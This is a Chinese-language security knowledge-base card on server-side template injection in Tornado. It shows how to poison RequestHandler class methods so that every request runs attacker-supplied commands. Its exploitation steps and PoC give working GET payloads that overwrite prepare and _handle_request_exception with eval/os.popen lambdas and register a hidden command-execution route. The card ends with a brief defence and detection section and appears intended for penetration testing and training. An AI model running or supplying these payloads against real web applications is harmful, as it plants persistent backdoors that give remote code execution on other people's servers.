---
id: web-python-ssti-tornado-class-method-poisoning-memshell
title: Tornado SSTI 类方法投毒内存马：覆写 RequestHandler.prepare/_handle_request_exception，connection.write 直写回显
type: scenario
domain: web
path: web/python/ssti
technique: tornado-ssti-class-method-poisoning-memshell
tags:
- python
- ssti
- tornado
- memshell
- persistence
- class-method-overwrite
- exception
- no-echo
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1092
  verified_at: '2026-12-12T22:07:31+08:00'
  notes: 已对照原文全文与9张图片核对：prepare覆盖（图04/05）、request.connection.write直写（图06/07）、_handle_request_exception覆盖（图08/09）三链均回显werqy3联想；路由注册变体图01/02/03一致；仅模板loader清空为原文前置小技巧；原文未写框架受影响版本，未设置；未复跑PoC
url: /docs/web/python/ssti/web-python-ssti-tornado-class-method-poisoning-memshell/
draft: false
kb_aliases:
- Tornado 内存马
- prepare 覆盖
- _handle_request_exception 覆盖
- connection.write 回显
- handler.__class__ 投毒
- 模板 loader 清空
- type() 动态注册路由
---

## 一句话结论

Tornado 模板注入拿到 `handler` 对象后，与其注册新路由，不如直接投毒类：`handler.__class__.prepare = lambda self: ...` 把 `RequestHandler.prepare`（每个请求进入业务方法前必经）换成执行 `eval`/`os.popen` 的 lambda，进程内所有后续请求都会触发，形成不依赖 URL 的常驻内存马；若页面不回显或请求在 `prepare` 阶段抛错，再用 `request.connection.write(bytes)` 绕过缓冲直接写连接，或覆写 `_handle_request_exception` 在异常路径执行并 `finish`；当 payload 通过「写模板文件再 render」注入时，需先清空 `RequestHandler._template_loaders` 让 Tornado 重新实例化 loader。

## 原理

- **每个请求新建 handler 实例**：Tornado 为每次请求创建新的 `RequestHandler` 实例，把恶意函数绑定到单个实例（`handler.foo = ...`）在请求结束后随实例销毁；要持久化必须改**类**（`handler.__class__`），让之后所有实例继承被替换的方法。
- **prepare 钩子**：`RequestHandler.prepare` 在每个请求的入口处（路由匹配后、业务 get/post 之前）被调用，替换它是覆盖面最广的投毒点：一次模板注入成功后，之后访问任意路径都会执行 `lambda self: self.write(eval(self.get_query_argument("cmd","id")))`，且不要求应用存在可注册路由的上下文。
- **回显与缓冲**：`self.write()` 只写入 `_write_buffer`，需要 `finish()`/`flush()` 才发送；在 `prepare` 中直接 `write` 后如果业务方法继续执行或抛异常，可能触发 `RuntimeError: Cannot write() after finish()` 或输出被错误页覆盖。`self.request.connection.write(data)` 直接向底层 HTTP 连接写原始字节，绕过缓冲区与 finish 状态限制，但需要自行保证响应格式（可配合 `_handle_request_exception`）。
- **异常路径投毒**：请求处理链任一环节抛异常都会进入 `RequestHandler._handle_request_exception`；把它换成 `lambda x, y: [x.write(str(eval(x.get_query_argument("cmd","id"))).encode()), x.finish()][0]`，即使业务代码在解析参数阶段就报错，也会先执行命令并把结果写出。列表表达式保证 `write` 与 `finish` 都会求值，`[0]` 取第一个元素避免额外返回值。
- **模板 loader 缓存**：Tornado 在 `self.render` 时按名称实例化 `tornado.template.Loader` 并缓存到 `RequestHandler._template_loaders`；如果题目把 name 参数写入模板文件再 render，第一次之后 loader 不会重建，后续 payload 不生效。先执行 `tornado.web.RequestHandler._template_loaders = {}` 清空缓存，才能让每次写入的新模板被加载。
- **路由注册变体**：若想新增专用入口，可在模板里用 `type("x",(__import__("tornado").web.RequestHandler,),{"get":lambda x: x.write(__import__('os').popen(x.get_argument('cmd')).read())})` 动态建类，再 `handler.application.add_handlers(".*", [("/4", <类>)])` 注册常驻路由（与既有的 application router 内存马思路一致，但这里用内联 `type()` 定义了恶意 handler）。

## 触发条件

- 用户输入被 Tornado 当作模板源码渲染（文件写入后 render、`render_string` 直接渲染等），上下文含默认的 `handler`/`request`。
- 进程内模板求值允许调用方法/属性（Tornado 原生模板语法即可，无 Jinja 沙箱）。
- 应用进程未重启（内存马只存在于当前进程）；模板 loader 缓存若已存在，需先清空以加载新写入的模板。
- 授权测试或演练环境；破坏性替换类方法会影响全站请求，需谨慎。

## 利用步骤

1. 确认 SSTI：`{{1+1}}` 返回 2；`{{handler.__class__}}` 可读；若通过文件写入注入，先请求一次触发，再在 payload 前加 `{% raw handler._template_loaders = {} %}` 之类清空加载器（或直接改 `tornado.web.RequestHandler._template_loaders`）。
2. 投毒 prepare 并验证常驻：提交 `{% raw handler.__class__.prepare = lambda self: self.write(str(eval(self.get_query_argument("cmd","id")))) %}`，随后请求任意路径带 `?cmd=__import__('os').popen('whoami').read()`。
3. 若回显异常（finish 后再写、异常页覆盖），改用 `self.request.connection.write((str(eval(...))).encode())` 直接写连接。
4. 若希望异常时也执行，覆写 `handler.__class__._handle_request_exception = lambda x, y: [x.write((str(eval(x.get_query_argument("cmd","id")))).encode()), x.finish()][0]`，再故意触发异常请求验证。
5. 需要固定入口时，用内联 `type()` 建恶意 handler 并 `add_handlers` 注册路由；收尾时重启进程即清除所有内存马痕迹。

## PoC

```text
# 1) 投毒类方法（每个请求必经 prepare）
GET /?name={% raw handler.__class__.prepare = lambda self: self.write(str(eval(self.get_query_argument("cmd","id")))) %}
GET /?cmd=__import__('os').popen('whoami').read()

# 2) 绕过缓冲直接写连接
GET /?name={% raw handler.__class__.prepare = lambda self: self.request.connection.write((str(eval(self.get_query_argument("cmd","id")))).encode()) %}

# 3) 异常路径投毒（异常时仍执行并回显）
GET /?name={% raw handler.__class__._handle_request_exception = lambda x, y: [x.write((str(eval(x.get_query_argument("cmd","id")))).encode()), x.finish()][0] %}
GET /?cmd=__import__('os').popen('whoami').read()

# 4) 路由注册变体（内联动态类 + add_handlers）
GET /?name={{handler.application.add_handlers(".*",[("/4",type("x",(__import__("tornado").web.RequestHandler,),{"get":lambda x: x.write(__import__('os').popen(x.get_argument('cmd')).read())}))])}}
GET /4?cmd=whoami
```

原文在本地 Tornado 服务（127.0.0.1:5000/8888）逐段验证：`/4?cmd=whoami`、`prepare` 投毒后 `?cmd=...`、异常处理覆盖后均回显 `werqy3\联想`。

## 变体与关联

- 路由级内存马（`default_router.add_rules`/`add_handlers`/`named_rules.target` 任意函数调用）见 [[web-python-ssti-tornado-application-router-arbitrary-call-memshell]]；本卡的增量是「类方法投毒」这一不依赖路由注册的持久化载体与异常路径利用。
- Tornado 上下文取参与 `connection.write`/`set_header` 等回显通道的通用技巧见 [[web-python-ssti-tornado-handler-request-bypass-echo]]。
- 其它模板引擎的进程内内存马思路可对照 Bottle 的语句注入卡 [[web-python-ssti-bottle-brace-strip-percent-line-memshell]]。
- 边界：应用重启/多进程部署（每个 worker 需分别投毒；仅命中被打的那个进程）、模板沙箱/白名单禁用方法调用、或 `prepare` 被框架二次覆盖时失效。

## 检测与防御

- 防御：严禁把用户输入当模板源码渲染（Tornado 的 `render_string` 只用于固定模板，变量走转义上下文）；对模板求值做 AST/白名单限制。
- 检测：进程内存中 `RequestHandler.prepare`/`_handle_request_exception` 的 `__code__` 指向非源码文件（lambda 的 `co_filename` 常为 `<string>`）是强特征；监控异常请求与可疑参数名（`name` 含 `{%`）。
- 响应：发现内存马后重启进程并排查注入入口；结合访问日志定位首次投毒请求的时间与 IP。
